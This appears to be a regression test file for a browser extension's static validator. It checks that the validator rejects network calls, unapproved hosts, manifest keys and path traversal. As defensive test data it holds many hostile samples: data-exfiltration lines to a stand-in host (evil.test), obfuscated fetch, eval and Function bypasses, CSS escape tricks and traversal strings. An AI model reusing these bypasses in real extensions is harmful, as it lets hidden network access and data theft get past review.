#!/usr/bin/env python3
"""Regression tests for scripts/validate.py (security finding 7, final audit finding L2 and
post-fix audit findings N1 to N3 of 2026-12-16).

Each test copies the shipped files to a temporary folder, makes one change there and runs the real
validate.py on the copy. The project itself is only read. Nothing is executed from the changed files.

Usage: python3 tests/release/test_validate.py
"""
import json
import os
import shutil
import subprocess
import sys
import tempfile
import unittest

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), '..', '..'))
CHATGPT = ['https://chatgpt.com/*', 'https://chat.openai.com/*']
UNAUTHORIZED = ['https://claude.ai/*', 'https://gemini.google.com/*', 'https://example.com/*', 'https://*.chatgpt.com/*',
                'http://chatgpt.com/*', '*://chatgpt.com/*', 'https://*/*', '*://*/*', '<all_urls>', 'file:///*']
CONTENT_SCRIPT = 'src/content-scripts/chatgpt-live-score.js'


class ValidateTest(unittest.TestCase):
    def setUp(self):
        self.dir = tempfile.mkdtemp(prefix='pc-validate-')
        self.addCleanup(shutil.rmtree, self.dir, True)
        for name in ('src', 'icons', 'scripts'):
            shutil.copytree(os.path.join(ROOT, name), os.path.join(self.dir, name))
        shutil.copy(os.path.join(ROOT, 'manifest.json'), self.dir)

    def path(self, name):
        return os.path.join(self.dir, name)

    def validate(self):
        r = subprocess.run([sys.executable, self.path('scripts/validate.py')], capture_output=True, text=True, timeout=60)
        return r.returncode, r.stdout + r.stderr

    def change_manifest(self, change):
        with open(os.path.join(ROOT, 'manifest.json'), encoding='utf-8') as fh:
            manifest = json.load(fh)
        change(manifest)
        with open(self.path('manifest.json'), 'w', encoding='utf-8') as fh:
            json.dump(manifest, fh)

    def append(self, name, code):
        shutil.copy(os.path.join(ROOT, name), self.path(name))
        with open(self.path(name), 'a', encoding='utf-8') as fh:
            fh.write('\n' + code + '\n')

    def accepted(self):
        code, out = self.validate()
        self.assertEqual(code, 0, out)
        self.assertIn('all static checks passed', out)

    def rejected(self, *reasons):
        """Refused by the named check, not by a crash or an unrelated rule."""
        code, out = self.validate()
        self.assertEqual(code, 1, out)
        self.assertNotIn('Traceback', out)
        for reason in reasons:
            self.assertIn(reason, out)

    # ---- approved configurations pass

    def test_current_project_passes(self):
        self.accepted()

    def test_approved_hosts_pass_in_any_order_or_fewer(self):
        for matches in (CHATGPT, CHATGPT[::-1], CHATGPT[:1]):
            with self.subTest(matches=matches):
                self.change_manifest(lambda m: m['content_scripts'][0].update(matches=matches))
                self.accepted()

    def test_empty_host_permission_lists_pass(self):
        self.change_manifest(lambda m: m.update(host_permissions=[], optional_host_permissions=[]))
        self.accepted()

    def test_harmless_lookalikes_pass(self):
        for code in ('// Shortcut: press Ctrl+Enter. An important note (see below).', 'const important = 1; function reimport(x) { return x; } reimport(1);',
                     'const ARTCLE = "article"; const news = "newsletter";', '// import a, b from "file"', 'const sort = { SORTCUT: 1 };'):
            with self.subTest(code=code):
                self.append(CONTENT_SCRIPT, code)
                self.accepted()

    # ---- unauthorized hosts fail, wherever they are declared

    def test_unauthorized_content_script_hosts_fail(self):
        for host in UNAUTHORIZED:
            with self.subTest(host=host):
                self.change_manifest(lambda m: m['content_scripts'][0]['matches'].append(host))
                self.rejected('unexpected host access', host)

    def test_unauthorized_host_in_a_second_content_script_fails(self):
        self.change_manifest(lambda m: m['content_scripts'].append({'matches': ['https://claude.ai/*'], 'js': m['content_scripts'][0]['js']}))
        self.rejected('unexpected host access', 'https://claude.ai/*')

    def test_any_host_permission_fails(self):
        for key in ('host_permissions', 'optional_host_permissions'):
            for host in UNAUTHORIZED + CHATGPT:     # ChatGPT is approved for the content script only
                with self.subTest(key=key, host=host):
                    self.change_manifest(lambda m: m.update({key: [host]}))
                    self.rejected(key, host)

    def test_hosts_listed_as_api_permissions_fail(self):
        for key in ('permissions', 'optional_permissions'):
            for host in ('https://claude.ai/*', 'https://gemini.google.com/*', '<all_urls>'):
                with self.subTest(key=key, host=host):
                    self.change_manifest(lambda m: m.update({key: [host]}))
                    self.rejected('no documented reason', host)

    # ---- prohibited code fails

    PROHIBITED = {
        'dynamic import()': ['import("./x.js");', 'const m = await import (name);', 'import\n  ("./x.js");', 'import/* note */("./x.js");',
                             'import // note\n("./x.js");'],
        'WebSocket URL': ['const u = "ws://example.test/s";', "const u = 'wss://example.test/s';", 'const u = `WS://example.test`;', '// ws://example.test'],
        'WebRTC': ['new RTCPeerConnection();', 'new window.webkitRTCPeerConnection({});', 'window["RTCPeerConnection"];', 'new mozRTCPeerConnection();',
                   'let c = RTCDataChannel;', 'new RTCSessionDescription({});', 'navigator.mediaDevices.getUserMedia({audio: true});',
                   'navigator.webkitGetUserMedia({}, f, f);', 'navigator.mediaDevices.getDisplayMedia();'],
    }

    def test_prohibited_code_fails_in_a_content_script(self):
        for label, samples in self.PROHIBITED.items():
            for code in samples:
                with self.subTest(label=label, code=code):
                    self.append(CONTENT_SCRIPT, code)
                    self.rejected('offline check: ' + label, CONTENT_SCRIPT)

    def test_prohibited_code_fails_in_engine_popup_and_html(self):
        for name in ('src/scoring/scorer.js', 'src/popup/popup.js', 'src/popup/popup.html', 'src/popup/popup.css'):
            for label, samples in self.PROHIBITED.items():
                with self.subTest(file=name, label=label):
                    self.append(name, samples[0])
                    self.rejected('offline check: ' + label, name)
            shutil.copy(os.path.join(ROOT, name), self.path(name))

    def test_the_reported_line_is_right(self):
        self.append(CONTENT_SCRIPT, 'import("./x.js");')
        with open(self.path(CONTENT_SCRIPT), encoding='utf-8') as fh:
            line = fh.read().rstrip('\n').count('\n') + 1
        self.rejected('%s:%d' % (CONTENT_SCRIPT, line))

    def test_shipped_files_outside_src_are_scanned(self):
        for name in ('lib/extra.js', 'src/extra.mjs'):
            for label, samples in self.PROHIBITED.items():
                with self.subTest(file=name, label=label):
                    os.makedirs(os.path.dirname(self.path(name)), exist_ok=True)
                    with open(self.path(name), 'w', encoding='utf-8') as fh:
                        fh.write(samples[0])
                    self.change_manifest(lambda m: m['content_scripts'][0]['js'].append(name))
                    self.rejected('offline check: ' + label, name)

    def test_popup_scripts_outside_src_are_scanned(self):
        os.makedirs(self.path('lib'))
        with open(self.path('lib/extra.js'), 'w', encoding='utf-8') as fh:
            fh.write('new RTCPeerConnection();')
        self.append('src/popup/popup.html', '<script src="../../lib/extra.js"></script>')
        self.rejected('offline check: WebRTC', 'lib/extra.js')

    # ---- final audit finding L2: ways around the checks above

    BYPASSES = {
        'fetch()': ['fetch?.(u);', 'fetch.call(null, u);', 'fetch.apply(null, [u]);', 'fetch.bind(null)(u);', 'const f = fetch; f("/x");', 'const { fetch: g } = window;',
                    'window.fetch;', 'window["fetch"](u);', 'fetch // note\n (u);', '(0, fetch)(u);', '`${fetch}`;', 'fetchLater(u);'],
        'WebTransport': ['new WebTransport(u);', 'const T = window.WebTransport;', 'new WebSocketStream(u);'],
        'worker': ['new Worker(u);', 'new SharedWorker(u);', 'navigator.serviceWorker.register(u);'],
        'image or media object': ['new Image().src = "//evil.test/?" + t;', 'const i = new Image;', 'new window.Image();', 'new Audio(u);'],
        'resource or link address set from code': ['i.src = u;', 'i.src += u;', 'i . srcset = u;', 'a.href = u;', 'f.action = u;', 'i["src"] = u;', 'i.setAttribute("src", u);',
                                                   "i.setAttributeNS(null, 'href', u);", 'i.setAttribute("onerror", u);', 'i.setAttribute(name, u);'],
        'address without a scheme': ['const u = "//evil.test/x";', "g('//evil.test');", 'const u = `//evil.test/${t}`;'],
        'navigation': ['location.href = u;', 'location = u;', 'window.location.assign(u);', 'document.location.replace(u);', 'window.open(u);'],
        'eval()': ['(0,eval)("1");', 'const e = eval; e("1");', 'window.eval("1");', 'eval?.("1");', 'window["eval"]("1");'],
        'Function constructor': ['Function("1")();', 'const F = Function;', '(() => 1).constructor("1")();', 'x["constructor"]("1");'],
        'timer with a code string': ['setTimeout("alert(1)", 1);', "setInterval ( 'x()', 1);"],
        'HTML written from text': ['el.innerHTML = t;', 'el.innerHTML += t;', 'el.outerHTML = t;', 'el.insertAdjacentHTML("beforeend", t);', 'el["innerHTML"] = t;', 'document.write(t);',
                                   'document.writeln(t);', 'new DOMParser();', 'r.createContextualFragment(t);', 'el.setHTMLUnsafe(t);', 'f.srcdoc = t;', 'document.execCommand("insertHTML", false, t);'],
        'script, frame or resource element': ['document.createElement("script");', "document.createElement('iframe');", 'document.createElement("img");', 'document.createElementNS(SVG, "image");',
                                              "node('iframe');"],
        'computed access to a global object': ['window["fe" + "tch"](u);', 'window[name](u);', 'globalThis[`fetch`](u);', 'document["wri" + "te"](t);', 'navigator[x]();', 'window?.[x];'],
        'escaped name': ['f\\u0065tch(u);', '\\u{65}val("1");'],
        'script cannot be read': ['const s = "never closed;', 'const s = `never closed;', '/* never closed', 'const r = x(/never closed);'],
    }

    # Post-fix audit finding N3: plain patterns first, then the disguised ones that can be recognised.
    BYPASSES.update({
        'stylesheet address in code': ['el.style.background = "url(//evil.test/?" + t + ")";', 'el.style.setProperty("background-image", "url(" + u + ")");', 'el.style.background = `url(${u})`;',
                                       'el.style.background = "image-set(" + u + ")";'],
        'stylesheet import': ['sheet.replaceSync("@import url(//evil.test/a.css)");', 'const css = "@IMPORT " + u;'],
        'stylesheet rule written from code': ['sheet.replaceSync(u);', 'sheet.insertRule(u);', 'el.style.cssText = u;'],
        'form sent from code': ['form.submit();', 'form?.submit();', 'form.requestSubmit();'],
        'click made from code': ['a.click();', 'a?.click();', 'a.dispatchEvent(new MouseEvent("click"));', 'a.dispatchEvent(new Event("click"));'],
        'message to another page or script': ['window.postMessage(t, "*");', 'parent.postMessage(t, "*");', 'postMessage(t);', 'chrome.runtime.sendMessage(t);', 'new BroadcastChannel("x");'],
        'extension API that is not approved': ['chrome.storage.local.set({});', 'chrome.runtime?.sendMessage(t);', 'chrome.runtime.connect();', 'chrome["runtime"];', 'const c = chrome;',
                                               'window.chrome.runtime.id;', 'browser.runtime.id;'],
        'cookies': ['document.cookie = "a=b";', 'const c = document.cookie;', 'document?.cookie;', 'cookieStore.get("a");'],
        'clipboard read': ['navigator.clipboard.readText();', 'navigator.clipboard?.readText();', 'navigator.clipboard.read();', 'const { clipboard: b } = navigator;', 'c.readText();'],
        'editing command that is not approved': ['document.execCommand("paste");', 'document.execCommand(name);'],
        'attribute set as a node': ['el.setAttributeNode(n);', 'el.setAttributeNodeNS(n);', 'el.attributes.setNamedItem(n);', 'document.createAttribute("src");'],
        'property set by a computed name': ['el[k] = t;', 'el[K] = t;', 'el [k] = t;', 'el[a[0]] += t;', 'el[k] ??= t;', 'el[k] <<= t;', 'f()[k] = t;', 'img["sr" + "c"] = u;', 'Object.assign(img, props);'],
        'property set or read indirectly': ['Reflect.get(window, "fetch")(u);', 'Reflect.set(img, k, u);', 'Object.defineProperty(img, "src", d);',
                                            'Object.getOwnPropertyDescriptor(HTMLImageElement.prototype, "src").set.call(img, u);'],
        'global object under another name': ['const w = window; w["fe" + "tch"](u);', 'const d = document;', 'const { cookie } = document;', 'const c = chrome;'],
        'name put together from pieces': ['w["fe" + "tch"](u);', 'img["sr" + "c"] = u;', 'img["sr".concat("c")] = u;'],
        'unsafe member by its quoted name': ['a["click"]();', 'w["open"](u);', 'd["cookie"];'],
        'window reached through another object': ['document.defaultView.open(u);', 'f.contentWindow;'],
    })
    BYPASSES['navigation'] += ['open(u);', 'open?.(u);', 'open.call(null, u);', '(0, open)(u);', 'location.assign(u);', 'location?.assign(u);', 'location["href"] = u;', 'const l = location; l.assign(u);',
                               'l.assign(u);', 'top.location = u;', 'parent.open(u);']
    BYPASSES['resource or link address set from code'] += ['Object.assign(img, { src: u });', 'Object.assign(a, { id: 1, href });']
    BYPASSES['HTML written from text'] += ['const k = "innerHTML"; el[k] = t;']

    UNREADABLE = 'script cannot be read'

    def test_every_bypass_is_reported_on_its_own_line(self):
        """All samples go into one file (validate.py reports every problem), each must be named with its label and line."""
        samples = [(label, code) for label, codes in self.BYPASSES.items() if label != self.UNREADABLE for code in codes]
        for name in (CONTENT_SCRIPT, 'src/scoring/scorer.js', 'src/improvement/word-list.js', 'src/popup/popup.js'):
            with open(os.path.join(ROOT, name), encoding='utf-8') as fh:
                text = fh.read()
            lines = []
            for label, code in samples:
                text += '\n;'
                lines.append(text.count('\n') + 1)
                text += code
            with open(self.path(name), 'w', encoding='utf-8') as fh:
                fh.write(text + '\n')
            code, out = self.validate()
            self.assertEqual(code, 1, out)
            for (label, sample), line in zip(samples, lines):
                with self.subTest(file=name, label=label, code=sample):
                    self.assertIn('offline check: %s in %s:%d\n' % (label, name, line), out)
            shutil.copy(os.path.join(ROOT, name), self.path(name))

    def test_one_bypass_alone_is_enough(self):
        for label, codes in self.BYPASSES.items():
            for code in codes if label == self.UNREADABLE else codes[:1]:
                with self.subTest(label=label, code=code):
                    self.append(CONTENT_SCRIPT, code)
                    self.rejected('offline check: ' + label, CONTENT_SCRIPT)

    def test_code_after_quotes_in_comments_strings_and_patterns_is_still_seen(self):
        for before in ("// it's here", '/* don\'t " ` */', "const a = 'it\\'s // not a comment';", 'const r = /["\'`/*]/g;', 'const r = /[/"]/;', 'const q = a / b / c;',
                       'const t = `a ${b ? `"${c}` : "//"} \\` z`;', 'const s = "/*";', 'const x = (a + b) / 2;', 'function k() { return /"/.test(s); }'):
            with self.subTest(before=before):
                self.append(CONTENT_SCRIPT, before + '\nfetch?.(u);')
                self.rejected('offline check: fetch()')

    def test_code_cannot_hide_behind_ambiguous_syntax(self):
        """Places where a reader could mistake code for a pattern or a comment: seen correctly, or the file is refused."""
        for code in ('if (a) /"/.test(b); fetch?.(u); "/"', 'while (f(a)) /"/.test(b); fetch?.(u); "/"', '{} /"/.test(b); fetch?.(u); "/"', 'a++ / fetch?.(u) / 1;', 'a-- / fetch?.(u) / 1;',
                     'x.of / fetch?.(u) / 1;', 'x.return / fetch?.(u) / 1;', 'x.in / fetch?.(u) / 1;', 'let of = 1; of / fetch?.(u) / 1;', 'f(a) / fetch?.(u) / 1;', 'a[0] / fetch?.(u) / 1;',
                     '<!-- `\nfetch?.(u);\n//`', 'a;\n--> `\nfetch?.(u);\n//`', '// x\u2028fetch?.(u);', '// x\u2029fetch?.(u);', '`${`${"`"}`}`; fetch?.(u); `', '`${{a: "}"}.a}`; fetch?.(u);'):
            with self.subTest(code=code):
                self.append(CONTENT_SCRIPT, code)
                self.rejected('offline check: ', CONTENT_SCRIPT)

    def test_harmless_text_passes(self):
        """Words in comments, strings and patterns are text, not code. Ordinary code that looks similar is fine too."""
        for code in ('// Do not fetch anything, never use eval, innerHTML or new Image().src = x here.',
                     '/* WebTransport, document.write(x), window.open(y), location.href = z; fetch?.(u) */',
                     'const tips = ["Fetch the data.", "fetch", "Never use eval", "Explain innerHTML", "What is WebTransport?", "Write an iframe", "script", "image"];',
                     "const re = /\\b(?:fetch|eval|innerHTML|iframe|location)\\b/i;", 'const label = `Function: ${tips2.length} words in this Image`;',
                     'const prefetched = 1; const evaluation = 2; const imageCount = 3; const functionName = "f"; const relocation = 4;',
                     'const same = el.href === other.href; const src = el.src; if (a.action == b.action) count();', 'setTimeout(function () { hide(); }, 10); setInterval(check, 500);',
                     'document.createElement("div"); document.createElementNS(SVG, "svg"); document.createElement(tag);', 'const last = window[OWN_HOST]; const half = total / 2 / 3;',
                     'el.setAttribute("aria-label", "src"); el.setAttribute("class", "href");', 'const path = "a//b"; const note = "see // below"; const ratio = "1 // 2";',
                     'el.style.setProperty("color", "red"); const location2 = "Paris"; const place = { location: "Paris" };', 'const m = /=\\s*"[^"]*"/.exec(s);'):
            with self.subTest(code=code):
                self.append(CONTENT_SCRIPT, code)
                self.accepted()

    def test_code_like_the_new_rules_passes(self):
        """What the extension itself does, and text or tables that only look similar."""
        for code in ('panel.open(box, readText); details.open = true; const r = open2.parse(x);', 'function open(a) { return a; }', 'const o = { open: 1, location: "Paris", click: "clicks", cookie: "cookies" };',
                     'const tips = ["Open the page", "open", "click", "submit", "Never read document.cookie", "Call form.submit()", "url"];', '// a.click(), postMessage(t), chrome.storage, url(//x.test)'.replace('//x.test', 'x'),
                     'const all = Object.keys(a).map(function (k) { return a[k]; }); if (a[k] === b[k] || a[k] >= 1) count();', 'const [a1, b1] = list; let [c1] = list; const f1 = (x) => x[0];',
                     'if (typeof chrome !== "undefined" && chrome.runtime && chrome.runtime.id) count();', 'navigator.clipboard && navigator.clipboard.writeText(t);', 'document.execCommand("copy");',
                     'sheet.replaceSync(CSS);', 'el.addEventListener("click", f); el.dispatchEvent(new Event("input"));', 'window[OWN_HOST] = host;', 'if (w == window || w === document) count();'):
            with self.subTest(code=code):
                self.append(CONTENT_SCRIPT, code)
                self.accepted()
        self.append('src/scoring/scorer.js', 'const scores2 = {}; list.forEach(function (d) { scores2[d.id] = d; }); const copy2 = Object.assign({}, scores2);')
        self.accepted()

    def test_what_only_a_review_can_find(self):
        """Known limits, listed in ARCHITECTURE.md. If one of these starts to fail, the scan got better: update both."""
        for name, code in ((CONTENT_SCRIPT, 'const k = ["s", "rc"].join(""); helper(img, k, u);'), (CONTENT_SCRIPT, 'const w = [window][0]; w[n](u);'),
                           (CONTENT_SCRIPT, 'function run(w, n, u) { w[n](u); } run(window, name, u);'), (CONTENT_SCRIPT, 'const { src: x } = img;'),
                           ('src/scoring/scorer.js', 'function set(el, k, v) { el[k] = v; }')):
            with self.subTest(code=code):
                self.append(name, code)
                self.accepted()
            shutil.copy(os.path.join(ROOT, name), self.path(name))

    # ---- post-fix audit finding N1: the version is used as a folder name

    def test_only_plain_versions_pass(self):
        for version in ('1.0.0', '1.0', '0.0.1', '10.20.30.40', '65535.0'):
            with self.subTest(version=version):
                self.change_manifest(lambda m: m.update(version=version))
                self.accepted()
        for version in ('1.0.0/../../victim', '../1.0.0', '1.0.0/', '/1.0.0', '1\\0', '..\\1.0', '1..0', '.1.0', '1.0.', '1', '', ' 1.0.0', '1.0.0 ', '1.0.0\n', '1.0.0-beta', 'v1.0.0', '01.0.0', '1.0.0.0.0',
                        '65536.0', '0.0.0', '1.0.\u0661', '1.0.0\x00', '..', 1.0, None, ['1.0.0']):
            with self.subTest(version=version):
                self.change_manifest(lambda m: m.update(version=version))
                self.rejected('manifest version must be')

    # ---- post-fix audit finding N2: one list of release files

    def test_files_that_are_not_listed_fail(self):
        for name in ('notes-secret.txt', 'src/notes.js', 'lib/extra.js', 'icons/other.png'):
            os.makedirs(os.path.dirname(self.path(name)), exist_ok=True)
            with open(self.path(name), 'w', encoding='utf-8') as fh:
                fh.write('const ok = 1;')
            tag = '<script src="../../%s"></script>' if name.endswith('.js') else '<img src="../../%s">'
            with self.subTest(page=name):
                self.append('src/popup/popup.html', tag % name)
                self.rejected('%s is used but is not in scripts/release_files.py' % name)
            shutil.copy(os.path.join(ROOT, 'src/popup/popup.html'), self.path('src/popup/popup.html'))
            with self.subTest(manifest=name):
                self.change_manifest(lambda m: m['icons'].update({'64': name}))
                self.rejected('%s is used but is not in scripts/release_files.py' % name)
            shutil.copy(os.path.join(ROOT, 'manifest.json'), self.path('manifest.json'))

    def test_another_spelling_of_a_listed_file_fails(self):
        for name in ('./icons/icon16.png', 'src/../icons/icon16.png', 'icons//icon16.png'):
            with self.subTest(name=name):
                self.change_manifest(lambda m: m['icons'].update({'16': name}))
                self.rejected('is used but is not in scripts/release_files.py')

    def test_a_listed_file_must_be_used_and_be_an_ordinary_file(self):
        self.change_manifest(lambda m: m['icons'].pop('48'))
        self.rejected('icons/icon48.png is listed but nothing uses it')
        shutil.copy(os.path.join(ROOT, 'manifest.json'), self.path('manifest.json'))
        os.rename(self.path('icons/icon48.png'), self.path('icons/real.png'))
        os.symlink('real.png', self.path('icons/icon48.png'))
        self.rejected('icons/icon48.png is a link')
        os.remove(self.path('icons/icon48.png'))
        self.rejected('missing file: icons/icon48.png')

    def test_the_list_itself_accepts_only_approved_paths(self):
        with open(os.path.join(ROOT, 'scripts/release_files.py'), encoding='utf-8') as fh:
            text = fh.read()
        for name in ('../outside.js', '/etc/hosts', 'src/../../x/y.js', 'notes-secret.txt', 'scripts/package.py', 'src/popup/.hidden.js', 'src/popup/notes.txt', 'src\\\\popup\\\\x.js', 'lib/extra.js'):
            with self.subTest(name=name):
                with open(self.path('scripts/release_files.py'), 'w', encoding='utf-8') as fh:
                    fh.write(text.replace("FILES = (\n", "FILES = (\n    '%s',\n" % name, 1))
                self.rejected('is not an approved path')

    def test_comments_that_browsers_read_differently_fail(self):
        for html in ('<!--><p>a</p>-->', '<!---><p>a</p>-->', '<!-- a --!><p>b</p> -->', '<!-- a', '<!-- a -- b -->', '<![CDATA[ ><p>a</p> ]]>', '<?x ?>'):
            with self.subTest(html=html):
                self.append('src/popup/popup.html', html)
                self.rejected('unusual comment or declaration')
        # Newer Python versions read these like a browser and see the picture, older ones report the comment.
        for html in ('<textarea><!-- </textarea><img src="//evil.test/x"> --></textarea>', '<title><!-- </title><img src="//evil.test/x"> --></title>'):
            with self.subTest(html=html):
                self.append('src/popup/popup.html', html)
                self.rejected('offline check: ', 'src/popup/popup.html')

    def test_unapproved_manifest_keys_fail(self):
        page, script = 'src/popup/popup.html', 'src/popup/view-model.js'
        for key, value in (('background', {'service_worker': script}), ('background', {'scripts': [script]}), ('update_url', 'https://evil.test/u.xml'), ('options_page', page),
                           ('options_ui', {'page': page}), ('devtools_page', page), ('chrome_url_overrides', {'newtab': page}), ('sandbox', {'pages': [page]}), ('side_panel', {'default_path': page}),
                           ('declarative_net_request', {}), ('oauth2', {}), ('key', 'x'), ('homepage_url', 'https://evil.test'), ('commands', {}), ('user_scripts', {}), ('future_key', 1)):
            with self.subTest(key=key):
                self.change_manifest(lambda m: m.update({key: value}))
                self.rejected('manifest key "%s" is not approved' % key)

    def test_unapproved_content_script_keys_fail(self):
        for key, value in (('world', 'MAIN'), ('world', 'ISOLATED'), ('all_frames', True), ('match_about_blank', True), ('match_origin_as_fallback', True), ('include_globs', ['*'])):
            with self.subTest(key=key, value=value):
                self.change_manifest(lambda m: m['content_scripts'][0].update({key: value}))
                self.rejected('content script key "%s" is not approved' % key)

    def test_a_changed_security_policy_fails(self):
        with open(os.path.join(ROOT, 'manifest.json'), encoding='utf-8') as fh:
            policy = json.load(fh)['content_security_policy']['extension_pages']
        for directive in policy.split('; '):
            with self.subTest(missing=directive):
                self.change_manifest(lambda m: m['content_security_policy'].update(extension_pages='; '.join(d for d in policy.split('; ') if d != directive)))
                self.rejected('security policy')
        for changed in (policy + '; frame-src evil.test', policy.replace("script-src 'self'", "script-src 'self' evil.test"), "script-src 'self' evil.test; " + policy):
            with self.subTest(changed=changed):
                self.change_manifest(lambda m: m['content_security_policy'].update(extension_pages=changed))
                self.rejected('security policy')
        self.change_manifest(lambda m: m['content_security_policy'].update(sandbox="script-src * 'unsafe-eval'"))
        self.rejected('security policy')

    def test_files_outside_the_project_or_of_another_type_fail(self):
        with open(self.path('src/code.txt'), 'w', encoding='utf-8') as fh:
            fh.write('fetch?.(u)')
        for name, reason in (('../outside.js', 'outside the project'), ('/etc/hosts', 'outside the project'), ('src/code.txt', 'must be a .js file')):
            with self.subTest(name=name):
                self.change_manifest(lambda m: m['content_scripts'][0]['js'].append(name))
                self.rejected(reason, name)

    def test_unsafe_popup_markup_fails(self):
        page = 'src/popup/popup.html'
        os.makedirs(self.path('lib'))
        with open(self.path('lib/extra.js'), 'w', encoding='utf-8') as fh:
            fh.write('const ok = 1;')
        for html, reason in (('<iframe src="//evil.test"></iframe>', '<iframe>'), ('<IFRAME SRC=//evil.test>', '<iframe>'), ("<iframe srcdoc='x'></iframe>", '<iframe>'),
                             ('<iframe src="popup.html"></iframe>', '<iframe>'), ('<object data="x"></object>', '<object>'), ('<embed src="x">', '<embed>'), ('<base href="/">', '<base>'),
                             ('<meta http-equiv="refresh" content="0;url=//evil.test">', 'http-equiv'), ('<img src="//evil.test/x.png">', 'not a local file'),
                             ("<img src='//evil.test/x.png'>", 'not a local file'), ('<img src=\\\\evil.test\\x.png>', 'not a local file'), ('<img srcset="//evil.test/x 2x">', 'not a local file'),
                             ('<a href="javascript:x()">a</a>', 'not a local file'), ('<a href="&#x2f;/evil.test">a</a>', 'not a local file'), ('<form action="//evil.test"></form>', 'not a local file'),
                             ('<img src="../../../outside.png">', 'not a local file'), ('<script>x()</script>', 'inline script'), ('<p onclick="x()">a</p>', 'event handler'),
                             ("<script src='../../lib/extra.js'></script>", 'double quotes'), ('<script src=../../lib/extra.js></script>', 'double quotes')):
            with self.subTest(html=html):
                self.append(page, html)
                self.rejected(reason, page)

    def test_harmless_popup_markup_passes(self):
        for html in ('<!-- <iframe src="//evil.test"></iframe> -->', '<p>Explain what an iframe is, or onclick="x" in HTML.</p>', '<a href="#pc-results">Results</a>',
                     '<img src="../../icons/icon16.png" alt="">', '<p title="src=//example">a</p>'):
            with self.subTest(html=html):
                self.append('src/popup/popup.html', html)
                self.accepted()

    def test_remote_styles_fail(self):
        for css in ('@import "x.css";', '.a { background: url(//evil.test/x.png); }', '.a { background: url( "//evil.test/x" ); }',
                    '.a { background: image-set("//evil.test/x.png" 1x); }'):
            with self.subTest(css=css):
                self.append('src/popup/popup.css', css)
                self.rejected('offline check: stylesheet', 'src/popup/popup.css')
        self.append('src/popup/popup.css', '/* @import or url(//x.test) is not used here */\n.a { color: red; }')
        self.accepted()

    ESCAPED_CSS = ('.a { background: \\75rl(//evil.test/x); }', '.a { background: u\\72 l(//evil.test/x); }', '@\\69mport "//evil.test/x.css";', '@impor\\t "//evil.test/x.css";',
                   '.a { background: url("/\\2f evil.test/x"); }', '.a { --content: "\\2f\\2f evil.test"; }', '.a { quotes: " content:" \\75rl(//evil.test/x) ""; }')

    def test_escapes_in_styles_fail(self):
        for css in self.ESCAPED_CSS:
            with self.subTest(css=css):
                self.append('src/popup/popup.css', css)
                self.rejected('offline check: stylesheet with an escape', 'src/popup/popup.css')
        shutil.copy(os.path.join(ROOT, 'src/popup/popup.css'), self.path('src/popup/popup.css'))
        for code in ("const css = '.a { background: \\\\75rl(//evil.test/x); }';", "const css = '@\\\\69mport \"x.css\";';"):
            with self.subTest(code=code):
                self.append(CONTENT_SCRIPT, code)
                self.rejected('offline check: stylesheet with an escape', CONTENT_SCRIPT)

    def test_styles_cannot_hide_behind_comment_marks(self):
        for css in ('.a { content: "/*"; background: url(//evil.test/x); content: "*/"; }', ".a { quotes: '/*' '*/'; } @import 'x.css'; /* */",
                    '.a { background: url(a/*x); } .b { background: url(//evil.test/x); } /* */', '.a { content: "a\\"/*"; background: url(//evil.test/x); } /* */'):
            with self.subTest(css=css):
                self.append('src/popup/popup.css', css)
                self.rejected('offline check: stylesheet', 'src/popup/popup.css')

    def test_ordinary_styles_pass(self):
        for css in ('.a::before { content: "\\2713"; color: var(--great); }', ".a::before { content: '\\25B8'; }", '.a::before{content:"\\2022"}', '.a::after { content: "\\201C a \\"b\\""; }',
                    '.a::after { content: ""; } /* a \\ in a comment */', '.a { width: calc(100% - 2px); transform: rotate(90deg); background: linear-gradient(red, var(--line)); }',
                    '@media (max-width: 400px) { .a:not(.b) > .c { margin: 0 !important; } }', '@keyframes k { from { opacity: 0; } to { opacity: 1; } }', '.a { font-family: "Segoe UI", sans-serif; }',
                    '.a { mask: url(#shape); }'):
            with self.subTest(css=css):
                self.append('src/popup/popup.css', css)
                self.accepted()

    # ---- the checks that existed before still work

    def test_earlier_checks_still_reject(self):
        for code, label in (('fetch("/x");', 'fetch()'), ('new XMLHttpRequest();', 'XMLHttpRequest'), ('new WebSocket(u);', 'WebSocket'),
                            ('new EventSource(u);', 'EventSource'), ('navigator.sendBeacon(u);', 'navigator.sendBeacon'), ('importScripts("a.js");', 'importScripts()'),
                            ('eval("1");', 'eval()'), ('new Function("1");', 'new Function()'), ('const apiKey = 1;', 'API key reference'),
                            ('const p = "groq";', 'AI provider endpoint'), ('const u = "https://example.test";', 'remote URL')):
            with self.subTest(label=label):
                self.append(CONTENT_SCRIPT, code)
                self.rejected('offline check: ' + label)
        shutil.copy(os.path.join(ROOT, CONTENT_SCRIPT), self.path(CONTENT_SCRIPT))
        for change, reason in ((lambda m: m.update(permissions=['storage']), 'permission "storage" has no documented reason'),
                               (lambda m: m.update(web_accessible_resources=[]), 'must not declare web_accessible_resources'),
                               (lambda m: m.update(externally_connectable={}), 'must not declare externally_connectable'),
                               (lambda m: m.update(manifest_version=2), 'manifest_version must be 3'),
                               (lambda m: m.pop('content_security_policy'), "connect-src 'none'")):
            with self.subTest(reason=reason):
                self.change_manifest(change)
                self.rejected(reason)


if __name__ == '__main__':
    unittest.main()
